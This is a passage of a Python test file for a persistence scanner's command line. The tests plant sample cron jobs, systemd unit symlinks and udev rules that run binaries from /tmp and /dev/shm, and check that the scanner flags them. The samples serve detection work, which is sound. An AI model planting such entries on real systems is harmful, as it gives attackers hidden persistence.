    assert "before entries were read for signs" in report["note"]
    pw.accept(manifest, **options)
    assert "suspicious" not in pw.check(manifest, **options), "the accepted baseline was reviewed"


def test_the_command_line_exits_1_when_an_entry_has_a_sign(machine, monkeypatch, capsys):
    root, _home, options, manifest = machine
    for name in ("baseline", "scan", "check", "accept"):
        real = getattr(pw, name)
        monkeypatch.setattr(pw, name, lambda *a, _real=real, **kw: _real(*a, **{**kw, **options}))
    from megalodon.cli import main

    def code(*argv):
        with pytest.raises(SystemExit) as exit_:
            main(["persistence", *argv])
        return exit_.value.code
    assert code("baseline", "--manifest", str(manifest)) == 0
    assert code("scan") == 0
    put(root / "etc/cron.d/placeholder", "* * * * * root /dev/shm/k\n")
    capsys.readouterr()
    assert code("scan") == 1
    assert json.loads(capsys.readouterr().out)["suspicious"][0]["location"] == "/etc/cron.d/placeholder"
    assert code("baseline", "--replace", "--manifest", str(manifest)) == 1, "reported, as the scheduler expects"
    assert code("check", "--manifest", str(manifest)) == 0, "reviewed at the baseline: not a change"


def test_a_link_into_a_temporary_folder_by_a_relative_or_dotdot_target_is_a_sign(machine):
    """A link was a sign only when its target, as written, began with /tmp: `../../../tmp/x` from
    /etc/systemd/system, or `/usr/../tmp/x`, leads there too."""
    root, _home, options, manifest = machine
    os.symlink("../../../tmp/.u/unit", root / "etc/systemd/system/relative.service")
    os.symlink("/usr/../dev/shm/.u/unit", root / "etc/systemd/system/dotdot.service")
    os.symlink("../../../usr/lib/systemd/system/plain.service", root / "etc/systemd/system/plain.service")
    report = pw.baseline(manifest, **options)
    signs = {item["location"]: [s["sign"] for s in item["signs"]] for item in report["suspicious"]}
    assert signs == {"/etc/systemd/system/relative.service": ["runs_from_temporary"],
                     "/etc/systemd/system/dotdot.service": ["runs_from_temporary"]}


def test_many_continued_lines_are_put_together_in_one_pass():
    """From review: a unit or rules file of short continued lines must not cost time growing with the square of
    its size. 300,000 of them took about 20 seconds when each line copied all that came before it."""
    import time
    many = "x \\\n" * 300_000
    started = time.monotonic()
    unit = list(pw._unit_lines("[Service]\nExecStart=/bin/true \\\n" + many + "y\n"))
    rules = list(pw._udev_lines('ACTION=="add", \\\n' + many + 'RUN+="/tmp/.x/run"\n'))
    assert time.monotonic() - started < 5
    assert unit[-1] == (2, "ExecStart=/bin/true  " + "x  " * 300_000 + "y")
    assert rules == [(1, 'ACTION=="add", ' + "x " * 300_000 + 'RUN+="/tmp/.x/run"')]


def test_a_long_rule_line_of_many_keys_is_read_in_one_pass():
    """From review: each key copied what was left of the line, so a line of many keys took time growing with the
    square of its length (1.4 MB took 15 seconds)."""
    import time
    line = 'ENV{A}="b", ' * 120_000 + 'RUN+="/tmp/.x/hook"\n'
    started = time.monotonic()
    found = pw._signs(line, "init", "/etc/udev/rules.d/99-long.rules")
    assert time.monotonic() - started < 5
    assert found == [dict(sign="runs_from_temporary", line=1)]


def test_a_file_read_only_in_part_lists_a_gap_and_a_change_past_it_is_seen(machine, monkeypatch):
    # ARTEX #1605: a part that was not read must not read like a clean one.
    root, _home, options, _manifest = machine
    monkeypatch.setattr(pw, "MAX_FILE_BYTES", 4096)
    monkeypatch.setattr(pw, "MAX_HASH_BYTES", 8192)
    padding = ("#" * 63 + "\n") * 64  # exactly MAX_FILE_BYTES of comments
    put(root / "etc/cron.d/padded", padding + "* * * * * root /tmp/.x/run\n")
    put(root / "etc/cron.d/fits", padding)
    put(root / "etc/cron.d/large", padding * 3)
    state = pw.snapshot(**options)
    entry = state["entries"]["cron:/etc/cron.d/padded"]
    assert "signs" not in entry and entry["unread_bytes"] == len("* * * * * root /tmp/.x/run\n")
    gaps = {gap["location"]: gap for gap in state["gaps"] if gap["category"] == "cron"}
    assert set(gaps) == {"/etc/cron.d/padded", "/etc/cron.d/large"}
    assert gaps["/etc/cron.d/padded"]["reason"].endswith("27 bytes after it were not")
    assert "unread_bytes" not in state["entries"]["cron:/etc/cron.d/fits"]
    assert state["entries"]["cron:/etc/cron.d/large"]["unhashed_bytes"] == 4096
    # A line added past what was read changes the hash; past what was hashed, the size.
    with open(root / "etc/cron.d/fits", "a") as stream:
        stream.write("* * * * * root /usr/bin/true\n")
    with open(root / "etc/cron.d/large", "a") as stream:
        stream.write("# more\n")
    changed = {f["location"]: f["detail"]["changed"] for f in pw.compare(state, pw.snapshot(**options))}
    assert changed == {"/etc/cron.d/fits": ["sha256"], "/etc/cron.d/large": ["size"]}
